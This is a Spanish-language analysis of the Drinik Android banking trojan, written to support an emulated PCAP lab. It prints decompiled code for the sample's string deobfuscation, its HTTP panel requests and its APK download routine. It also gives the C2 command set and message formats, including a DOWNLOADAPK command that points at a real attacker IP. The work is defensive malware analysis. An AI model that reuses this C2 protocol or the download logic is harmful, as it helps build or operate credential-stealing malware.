Drinik, identificado por MITRE ATT&CK como [S1054](https://attack.mitre.org/software/S1054/), es un troyano bancario diseñado para robar credenciales a la población india mediante la suplantación de un servicio de pago de impuestos. Lo que podían ver las víctimas era, a todos los efectos, un servicio legítimo:

![Captura del análisis de Drinik](<images/drinik.png>)

El malware utiliza dos canales complementarios para el mando y control. La evolución y las capacidades de la familia fueron documentadas por Cyble en un [análisis conservado por Web Archive](https://web.archive.org/web/20221114031945/https%3A//blog.cyble.com/2022/10/27/drinik-malware-returns-with-advanced-capabilities-targeting-indian-taxpayers/). Las órdenes pueden llegar mediante Firebase Cloud Messaging (FCM), mientras que el registro de la víctima, el envío del token y los resultados funcionales se transmiten mediante peticiones HTTP a un panel propio. Esto es precisamente la técnica [T1481.003, Web Service: One-Way Communication](https://attack.mitre.org/techniques/T1481/003/). FCM transporta la orden hacia el terminal, pero la respuesta funcional no regresa por ese servicio: la muestra la envía al panel mediante HTTP.

También permite representar [T1407, Download New Code at Runtime](https://attack.mitre.org/techniques/T1407/). El operador puede ordenar la descarga de una aplicación desde una dirección determinada y, por separado, solicitar su instalación si el dispositivo lo permite. Por tanto, la descarga no implica que la aplicación se instale automáticamente, como suele ser el caso si recordamos otros malwares analizados.

El PCAP final de T1481.003 resegmenta ocho tramas TLS que excedían 1514 B. Conserva los bytes del flujo y los SYN; la captura anterior y los hashes constan en `02-analysis/metadata/inventario/DRINIK_RESEGMENTACION_MTU_20261227.md`.

El análisis se apoya en la APK abierta en JADX:

| Artefacto estudiado       | Función                      | SHA-256                                                            |
| ------------------------- | ---------------------------- | ------------------------------------------------------------------ |
| APK `lincoln.auy.iAssist` | Aplicación analizada en JADX | `86acaac2a95d0b7ebf60e56bca3ce400ef2f9080dbc463d6b408314c265cb523` |

Los fragmentos siguientes proceden del código descompilado. Se han sustituido únicamente las cadenas resueltas y algunos nombres locales para mejorar su lectura; las condiciones, constantes y llamadas que determinan el tráfico se conservan.

### División de canales de red

La muestra interviene en cinco conversaciones lógicas. Algunas pertenecen al terminal y otras al lado del operador, distinción necesaria para no atribuir a la APK peticiones que solo existen en la infraestructura de FCM.

| Canal                  | Extremo y procedencia                                                         | Función                                                                                                              |
| ---------------------- | ----------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------- |
| Firebase Installations | `firebaseinstallations.googleapis.com:443`, fijado por la biblioteca incluida | Obtención o renovación de la identidad de instalación y de su token de autenticación mediante HTTPS.                 |
| Registro y entrega FCM | Infraestructura de Google gestionada por Google Play Services                 | Obtención del token FCM y entrega cifrada de mensajes `data` a `FirebaseMessagingService`.                           |
| Publicación FCM        | `fcm.googleapis.com:443`, utilizado por el panel                              | Envío, desde el lado del operador, de un mensaje dirigido al token de la víctima. La APK no construye esta petición. |
| Panel HTTP             | URL almacenada en `API`; por defecto `gia.3utilities.com:80/iaserver.php`     | Registro, estado, resultados, consultas auxiliares y subida de datos mediante formularios HTTP.                      |
| Descarga               | URL incluida en `DOWNLOADAPK`                                                 | Recuperación de `AApk.apk` mediante `DownloadManager`. El esquema, el host y el puerto proceden de la orden.         |

### Tratamiento de cadenas ofuscadas

La clase `Mbo` oculta la mayoría de los literales mediante la operación `bhx()`. El método divide la cadena por el separador ` 5-`, convierte cada elemento a entero y suma siete antes de interpretarlo como carácter:

```java
static String bhx(int guard, String encoded) {
    String[] values = encoded.split(" 5-");
    StringBuilder decoded = new StringBuilder();

    if (guard > values.length) {
        return "";
    }

    for (String value : values) {
        decoded.append((char) (Integer.parseInt(value) + 7));
    }
    return decoded.toString();
}
```

El primer argumento solo actúa como una comprobación de longitud; no participa en la transformación de cada carácter. Este mecanismo permite recuperar (entre otros valores) `CMD`, `processCMD`, `processCMDdirect`, `API`, `Token`, `insertServerCMD`, `DOWNLOADAPK`, `INSTALLAPK`, `http://gia.3utilities.com/iaserver.php` y `AApk.apk`. En resumen, los literales se obtienen a partir de este método.

### Estructura general del canal HTTP

El servicio de accesibilidad `lincoln.auy.iAssist.Oce` concentra el despachador de órdenes y las comunicaciones con el panel. Durante `onCreate()` crea varias colas de solicitudes de red y carga la URL desde las preferencias. Tras resolver las cadenas ofuscadas, las instrucciones relevantes son:

```java
this.bns = Volley.newRequestQueue(this);
this.bnq = Volley.newRequestQueue(this);
this.je = Volley.newRequestQueue(this);

adu = this.fp.getString(
    "API",
    "http://gia.3utilities.com/iaserver.php"
);
```

La variable estática `adu` conserva la URL utilizada por `lp()`. El valor predeterminado emplea HTTP claro sobre TCP/80. El método `lp()` crea una petición de tipo `POST`; la subclase devuelve sin modificaciones el mapa recibido como parámetros:

```java
private StringRequest lp(
        String operation,
        Map<String, String> params,
        Context context) {
    return new StringRequest(
        Request.Method.POST,
        adu,
        new Response.Listener<String>() {
            @Override
            public void onResponse(String response) {
                dww(operation, response);
            }
        },
        new Response.ErrorListener() {
            @Override
            public void onErrorResponse(VolleyError error) {
                dwy(operation, error.toString());
            }
        }
    ) {
        @Override
        protected Map<String, String> getParams() {
            return params;
        }
    };
}
```

La función `ne()` incorpora después la petición a la cola indicada. La muestra hace uso de Volley, una biblioteca que permite mandar peticiones HTTP. Volley codifica los elementos de `getParams()` como un formulario, por lo que una operación genérica presenta esta forma semántica:

```http
POST /iaserver.php HTTP/1.1
Host: gia.3utilities.com
Content-Type: application/x-www-form-urlencoded

CMD=<operacion>&Uid=<uid>&<campo_adicional>=<valor>
```

Los resultados y mensajes de estado emplean `insertServerCMD` y el campo `ServerCMD`. El despachador construye confirmaciones con el comando recibido, un resultado y el terminador `##-##`; otras rutinas, como `cao()`, envían mensajes directos con una marca temporal:

```http
POST /iaserver.php HTTP/1.1
Host: gia.3utilities.com
Content-Type: application/x-www-form-urlencoded

CMD=insertServerCMD&Uid=<uid>&ServerCMD=D:::<fecha> -- <mensaje>##-##
```

Además de estas dos operaciones, el código prepara otros formularios para el mismo panel.

| Valor de `CMD` | Función observada |
|---|---|
| `Activate` | Registra o activa la víctima con su token, identificador, estado de accesibilidad y datos básicos del dispositivo. |
| `Ping` | Envía una baliza con `Uid` y `AccStat`; la respuesta puede contener `cmddata`. |
| `ScreenState` | Comunica el estado de la pantalla. |
| `UpdateAccStat` | Actualiza el estado del servicio de accesibilidad. |
| `R4VSent` | Informa del avance del flujo de verificación móvil. |
| `readdeviceVerificationStatus` | Consulta el estado de verificación y procesa una respuesta separada por `:::`; esta respuesta puede proporcionar la URL de la primera descarga. |
| `Sms` | Envía datos de SMS acumulados junto con los campos auxiliares previstos por la muestra. |
| `FileUpload` | Transfiere un fichero codificado mediante `encodedFile`, `fileName` y, de forma opcional, `Bucket`. |
| `INSPECTION` | Envía información de inspección de interfaz. |
| `getClientCMD` | Recupera órdenes mediante sondeo HTTP como alternativa a FCM. |
| `getLogingStat` | Consulta el estado de inicio de sesión mantenido por el panel. |

Las respuestas no comparten un formato único. Por ejemplo, `dww()` interpreta JSON para algunas operaciones, cadenas delimitadas por `:::` para otras y respuestas textuales de éxito en casos concretos. La realidad es que este canal contiene mucha variabilidad y no es sencillo de generalizar. 

### Estructura general del canal FCM

La APK no publica mensajes en FCM. Esa acción corresponde al lado del operador, que ya debe conocer el token comunicado por la víctima. Un ejemplo de mensaje que el panel debe mandar es el siguiente.

```http
POST /v1/projects/<project_id>/messages:send HTTP/1.1
Host: fcm.googleapis.com
Content-Type: application/json

{
  "message": {
    "token": "<token_fcm>",
    "data": {
      "CMD": "DOWNLOADAPK:::http://192.3.124.14/AApk.apk"
    }
  }
}
```

Firebase entrega después el mensaje al terminal por un canal TLS gestionado por Google Play Services. El callback de la aplicación recibe un mapa equivalente a:

```json
{
  "data": {
    "CMD": "<comando>"
  }
}
```

El despachador utiliza `:::` para separar el nombre y los argumentos:

```text
<nombre_comando>:::<arg1>:::<arg2>
```

También acepta colas con varios comandos y retardos. El separador `##-##` divide órdenes y `####` asocia un retardo a la orden precedente. Antes de procesar la cola, el código restaura tres secuencias escapadas: `#D#` representa `:::`, `#A#` representa `####` y `#B#` representa `##-##`. Un ejemplo genérico de la estructura comentada es:

```text
CMD1:::arg1####1000##-##CMD2:::arg1:::arg2
```

Entre las órdenes reconocidas se encuentran las siguientes:

| Comando en `data.CMD` | Función observada |
|---|---|
| `DOWNLOADAPK:::<url>` | Entrega la URL a `DownloadManager` y fija el destino `Downloads/AApk.apk`. |
| `INSTALLAPK` | Inicia una sesión de `PackageInstaller` para el fichero ya descargado, siempre que la aplicación pueda solicitar instalaciones. |
| `PERMISSIONS:::<modo>` | Abre o automatiza los flujos de permisos previstos por el servicio de accesibilidad. |
| `KEEPDEVICEAWAKE` | Modifica el estado usado para mantener el dispositivo activo. |
| `CLICKS:::<coordenadas>` | Solicita gestos de pulsación mediante el servicio de accesibilidad. |
| `CHECKOVERLAY` | Comprueba los overlays activos y prepara el estado correspondiente. |
| `CONNECT` | Reactiva la rutina de conexión del servicio principal. |
| `ABORTSEQUENCE` | Interrumpe la secuencia de acciones en curso. |
| `KILLSOUND` | Ejecuta la rutina destinada a silenciar el dispositivo. |
| `DEFOREGROUNDIFY` | Modifica el estado de primer plano del servicio. |
| `UNBLOCK_NON_CONTACT_CALLS` | Desactiva el bloqueo de llamadas de números ajenos a los contactos. |
| `FORWARDSMS` y `812` | Preparan el reenvío de SMS; `812` se transforma en `FORWARDSMS`. |
| `BLOCKSMS`, `UNBLOCKSMS` y `400` | Cambian el estado de bloqueo de SMS; `400` actúa como alias de desbloqueo. |
| `DELETE_FILE:::<ruta>` | Intenta borrar el fichero indicado y comunica el resultado. |
| `IDLESTATE` | Comprueba el estado interactivo del dispositivo. |
| `Ping` | Activa la rutina local de baliza. |

### Registro y mantenimiento del token FCM

Tras las explicaciones de alto nivel sobre los dos canales principales, conviene ya empezar el estudio secuencial de qué ocurre a nivel de red. Primero, el panel necesita conocer un token FCM antes de poder dirigir un mensaje a la víctima. En una instalación sin identidad válida almacenada, la biblioteca Firebase Installations incluida en la APK crea primero una instalación mediante `FirebaseInstallationServiceClient`. El cliente fija HTTPS, el dominio de Firebase y la ruta del proyecto. La representación lógica del cuerpo se muestra sin la compresión GZIP que aplica la biblioteca:

```http
POST /v1/projects/<project_id>/installations HTTP/1.1
Host: firebaseinstallations.googleapis.com
Content-Type: application/json
Content-Encoding: gzip
Cache-Control: no-cache
X-Android-Package: lincoln.auy.iAssist
X-Android-Cert: <huella_del_certificado>
x-goog-api-key: <firebase_api_key>

{
  "fid": "<firebase_installation_id>",
  "appId": "<google_app_id>",
  "authVersion": "FIS_v2",
  "sdkVersion": "a:17.0.1"
}
```

Una respuesta correcta proporciona el identificador de instalación, el token de actualización y un token de autenticación:

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
  "name": "projects/<project_id>/installations/<firebase_installation_id>",
  "fid": "<firebase_installation_id>",
  "refreshToken": "<fis_refresh_token>",
  "authToken": {
    "token": "<fis_auth_token>",
    "expiresIn": "<ttl>"
  }
}
```

Esto permite obtener una "identidad de instalación de Firebase", lo cual no es el token aún. Digamos que es el paso previo a obtener un token en el ecosistema FCM. Una vez disponible la identidad, `GmsRpc.getToken()` prepara el registro FCM y delega el transporte en Google Play Services. El objeto lógico local contiene estos valores:

```text
scope=*
sender=<gcm_defaultSenderId>
subtype=<gcm_defaultSenderId>
gmp_app_id=<google_app_id>
gmsv=<google_play_services_version>
osv=<android_sdk>
app_ver=<version_code>
app_ver_name=<version_name>
firebase-app-name-hash=<hash>
Goog-Firebase-Installations-Auth=<fis_auth_token>
appid=<firebase_installation_id>
cliv=fcm-23.0.6
Firebase-Client-Log-Type=<valor_opcional>
Firebase-Client=<valor_opcional>
```

Este `Bundle` expresa los parámetros entregados a Google Play Services, este proceso local se encarga por su cuenta de generar la petición de registro de token sobre la infraestructura de Google, por lo que aquí la muestra no permite sacar más información al respecto. Eso sí, la respuesta lógica contiene `registration_id=<token_fcm>`, que termina llegando al callback `ehy.onNewToken()`.

La clase `ehy`, que hereda de `FirebaseMessagingService`, guarda el token y marca su envío como pendiente:

```java
public void onNewToken(String token) {
    super.onNewToken(token);

    this.fp = getSharedPreferences("lincoln.auy.iAssist.zero", 0);
    this.fp.edit().putString("Token", token).apply();
    this.fp.edit().putBoolean("TokenSent", false).apply();

    if (this.fp.getBoolean("SystemActive", false)) {
        startService(
            new Intent(this, Oce.class)
                .putExtra("processCMD", "Token:::" + token)
        );
    }
}
```

La llamada exacta cambia a `startForegroundService()` cuando las notificaciones están deshabilitadas. Si `SystemActive` todavía es falso, el token permanece en preferencias; `Oce.onStartCommand()` comprueba después que exista, que `TokenSent` continúe a falso y que haya transcurrido el intervalo de reintento antes de volver a despachar `Token:::<valor>`.

El método `eil()` convierte ese comando interno en el formulario destinado al panel:

```java
private void eil(Context context, String token) {
    HashMap<String, String> params = new HashMap<>();
    params.put("Uid", this.fp.getString("UID", ""));
    params.put("Token", token);
    params.put("CMD", "Token");

    this.fp.edit()
        .putLong("TokenLastSent", System.currentTimeMillis())
        .apply();

    ne(context, lp("Token", params, this), this.je, false);
}
```

La secuencia de habilitación del canal push queda así delimitada: Firebase proporciona la identidad y el token FCM, la aplicación conserva ese token y `Oce` lo comunica al panel mediante el POST HTTP `CMD=Token`. Solo después el lado del operador dispone del identificador necesario para publicar una orden dirigida a esa instalación. Conviene aquí tener clara una cuestión, el hecho de que la petición y respuesta de obtención del token no puedan ser reconstruidas no se debe tomar como una limitación. Dicho tráfico va cifrado y en ningún momento va a ser un punto de detección para un sistema NGFW/IDS/IPS, al ser un servicio completamente legítimo. 

### Recepción de comandos por FCM

La recepción se implementa en el método `ehy.onMessageReceived()`. El código exige que el mapa `data` contenga `CMD`. Si el valor incluye los separadores de cola, utiliza el extra `processCMDdirect`; para una orden simple utiliza `processCMD`. El código que lo define es:

```java
public void onMessageReceived(RemoteMessage message) {
    if (message.getData().isEmpty()) {
        return;
    }

    String command = Objects.requireNonNull(
        message.getData().get("CMD")
    );
    String extra = command.contains("##-##") || command.contains("####")
        ? "processCMDdirect"
        : "processCMD";

    Intent intent = new Intent(this, Oce.class)
        .putExtra(extra, command);

    if (NotificationManagerCompat.from(this).areNotificationsEnabled()) {
        startService(intent);
    } else {
        startForegroundService(intent);
    }
}
```

Para los ámbitos de los que trata el estudio, integrar T1407 es tan sencillo como hacer uso de esta orden:

```json
{
  "data": {
    "CMD": "DOWNLOADAPK:::http://192.3.124.14/AApk.apk"
  }
}
```

El método `Oce.onStartCommand()` entrega `processCMD` a `aes()` (aunque se llame aes, este método no tiene relación alguna con el algoritmo de cifrado simétrico). El despachador separa el comando por `:::` y, en la rama `DOWNLOADAPK`, pasa la URL a `btz()`:

```java
if ("DOWNLOADAPK".equals(commandName)) {
    if (parts.length > 1) {
        btz(
            "downloadComplete",
            parts[1].trim(),
            false,
            DownloadManager.Request.VISIBILITY_VISIBLE_NOTIFY_COMPLETED
        );
    }
}
```

El tercer argumento determina si el APK debe instalarse al terminar la descarga. En particular, `btz()` guarda `installAfterDownload=false`, por lo que la operación se limita inicialmente a descargar el fichero. Antes de iniciar la transferencia, el método elimina posibles copias anteriores de artefactos de red previamente descargados, reinicia los indicadores que registran el estado de la descarga y registra dinámicamente el receptor `Tbk`. Este receptor queda a la espera de la acción `DOWNLOAD_COMPLETE`, mediante la cual Android notificará a la aplicación que la descarga ha finalizado.

```java
private void btz(
        String completionKey,
        String url,
        boolean installAfterDownload,
        int notificationVisibility) {
    IntentFilter filter = new IntentFilter(
        "android.intent.action.DOWNLOAD_COMPLETE"
    );

    aes(1L, 0, "DELETE_FILE:::AApk.apk:::0", 1L);
    this.bud = new Tbk();
    aes(1L, 0, "DELETE_FILE:::iAssist.apk:::0", 1L);

    this.fp.edit().putBoolean(completionKey, false).apply();
    this.fp.edit()
        .putBoolean("installAfterDownload", installAfterDownload)
        .apply();
    registerReceiver(this.bud, filter);

    DownloadManager.Request request = new DownloadManager.Request(
        Uri.parse(url)
    );
    request.setNotificationVisibility(notificationVisibility);
    request.setDestinationInExternalPublicDir(
        Environment.DIRECTORY_DOWNLOADS,
        "AApk.apk"
    );
    ((DownloadManager) getSystemService("download")).enqueue(request);
}
```

Una vez encolada la transferencia, el propio `aes()` construye el asentimiento de haber recibido la orden de descarga, mediante `insertServerCMD`. Este mensaje se comunica por el canal HTTP.

```http
POST /iaserver.php HTTP/1.1
Host: gia.3utilities.com
Content-Type: application/x-www-form-urlencoded

CMD=insertServerCMD&Uid=<uid>&ServerCMD=<estado>DOWNLOADAPK:::http://192.3.124.14/AApk.apk has been executed - <resultado>##-##
```

La transferencia posterior (finalmente la descarga como tal) se dirige al extremo incluido en la orden. Un ejemplo sería:

```http
GET /AApk.apk HTTP/1.1
Host: 192.3.124.14

HTTP/1.1 200 OK
Content-Type: application/vnd.android.package-archive
Content-Length: <longitud>

<contenido_inerte_con_formato_de_apk>
```

Cuando Android emite `DOWNLOAD_COMPLETE`, `Tbk` marca la descarga como completada y obtiene el nombre de paquete del fichero almacenado:

```java
if ("android.intent.action.DOWNLOAD_COMPLETE".equals(intent.getAction())) {
    this.fp.edit().putBoolean("downloadComplete", true).apply();
    this.fp.edit().putString(
        "downloadedPackageName",
        new Oce().ded(
            Environment.getExternalStoragePublicDirectory(
                Environment.DIRECTORY_DOWNLOADS
            ).getAbsolutePath() + File.separator + "AApk.apk",
            context
        )
    ).apply();

    if (this.fp.getBoolean("firstDownloadStarted", false)) {
        startService(
            new Intent(context, Oce.class)
                .putExtra(
                    "processCMD",
                    "SendMessage:::firstDownloadCompleted!"
                )
        );
        this.fp.edit().putBoolean("firstDownloadCompleted", true).apply();
        this.fp.edit().putBoolean("firstDownloadStarted", false).apply();
    }
}
```

Posteriormente, `SendMessage` llama primero a `cao()` y produce un mensaje directo:

```http
POST /iaserver.php HTTP/1.1
Host: gia.3utilities.com
Content-Type: application/x-www-form-urlencoded

CMD=insertServerCMD&Uid=<uid>&ServerCMD=D:::<fecha> -- firstDownloadCompleted!##-##
```

Después, la orden interna continúa hasta la confirmación genérica del despachador, por lo que puede aparecer otro POST que indique la ejecución de `SendMessage`. La finalización de la descarga puede generar así más de un retorno HTTP, pero ninguno debe confundirse con la transferencia del APK.

La instalación pertenece a otra rama del código, `INSTALLAPK`. En nuestro caso, T1407 solo implica descarga de código (lo cual ya ha sucedido) y por lo tanto podemos cerrar el análisis en este punto.

### Secuencia comunicativa

La secuencia representa un flujo de red fidedigno a lo comentado.

```mermaid
sequenceDiagram
    participant V as Terminal Android
    participant N as DNS
    participant F as Firebase y FCM
    participant C as Panel HTTP
    participant D as Servidor de descarga

    V->>N: Consulta A de firebaseinstallations.googleapis.com
    N-->>V: Direccion de Firebase
    V->>F: HTTPS POST de alta de la instalacion FIS
    F-->>V: Identidad y tokens FIS
    V->>F: Registro FCM gestionado por Google Play Services
    F-->>V: Token FCM

    V->>N: Consulta A de gia.3utilities.com
    N-->>V: Direccion del panel
    V->>C: HTTP POST con CMD Token
    C-->>V: Respuesta HTTP

    C->>F: HTTPS POST messages send con data CMD
    F-->>C: Confirmacion tecnica de FCM
    F->>V: Entrega TLS del mensaje FCM
    V->>V: ehy entrega DOWNLOADAPK a Oce
    V->>V: Oce prepara la limpieza y encola DownloadManager

    par Retornos HTTP asincronos
        V->>C: POST insertServerCMD con resultados y acuse
        C-->>V: Respuestas HTTP
    and Descarga del APK
        V->>N: Consulta A del host recibido en la orden
        N-->>V: Direccion del servidor de descarga
        V->>D: HTTP GET de AApk.apk
        D-->>V: Contenido del APK
    end

    V->>V: Tbk procesa DOWNLOAD_COMPLETE
    opt firstDownloadStarted ya estaba activo
        V->>C: POST insertServerCMD con firstDownloadCompleted
        C-->>V: Respuesta HTTP
        V->>C: POST insertServerCMD con el acuse de SendMessage
        C-->>V: Respuesta HTTP
    end
```

### Laboratorio de generación del PCAP

El laboratorio reproduce el flujo mediante un cliente y varios servicios Python aislados; no ejecuta la APK. Esta decisión se ha tomado tras estudiar cómo han evolucionado las diferentes APIs que utiliza el troyano. Esto es necesario puesto que la muestra tiene una dependencia importante con Google Play Services. Este proceso local depende de la versión de API Android, pero también de otros factores. Por lo tanto, usar una máquina virtual en la API requerida por el malware no solventa el problema y habría que analizar la compatibilidad con la versión de  Google Play Services que trae la imagen por defecto. El protocolo de comunicación no es complejo y por lo tanto la emulación completa en Python es completamente viable. La configuración es:

| Entidad | Dirección y servicio | Procedencia |
|---|---|---|
| Víctima emulada | `10.105.4.10` | Dirección privada asignada al cliente dentro de la topología aislada. |
| Resolutor DNS | `8.8.8.8:53` | Dirección publicada para Google Public DNS; el servicio se emula dentro del *namespace* y no se contacta con Google. |
| Firebase | `172.217.114.4:443` y `108.177.15.188:5228` | Respuestas A obtenidas el 20 de agosto de 2026 para `firebaseinstallations.googleapis.com` y `mtalk.google.com`. Son infraestructura legítima de Google y no IOC de Drinik. |
| Panel de Drinik | `198.12.107.13:80` | IOC asociado con `gia.3utilities.com` y publicado por Cyble en el [análisis de la variante estudiada](https://web.archive.org/web/20221114031945/https%3A//blog.cyble.com/2022/10/27/drinik-malware-returns-with-advanced-capabilities-targeting-indian-taxpayers/). |
| Servidor de descarga | `192.3.124.14:80` | IOC publicado por Cyble en una [campaña posterior de Drinik](https://cyble.com/blog/indian-taxpayers-face-a-multifaceted-threat-with-drinik-malwares-return/) que descargaba `Child.apk`; el laboratorio lo combina de forma explícita con la ruta `/AApk.apk` requerida por este escenario. |

La API FCM del laboratorio funciona sobre HTTP/1.1 protegido mediante TLS y el canal de entrega usa un protocolo de líneas sintético. Ambos conservan la causalidad y el contenido lógico necesarios para el análisis, pero no reproducen el protocolo interno completo de Google Play Services. 
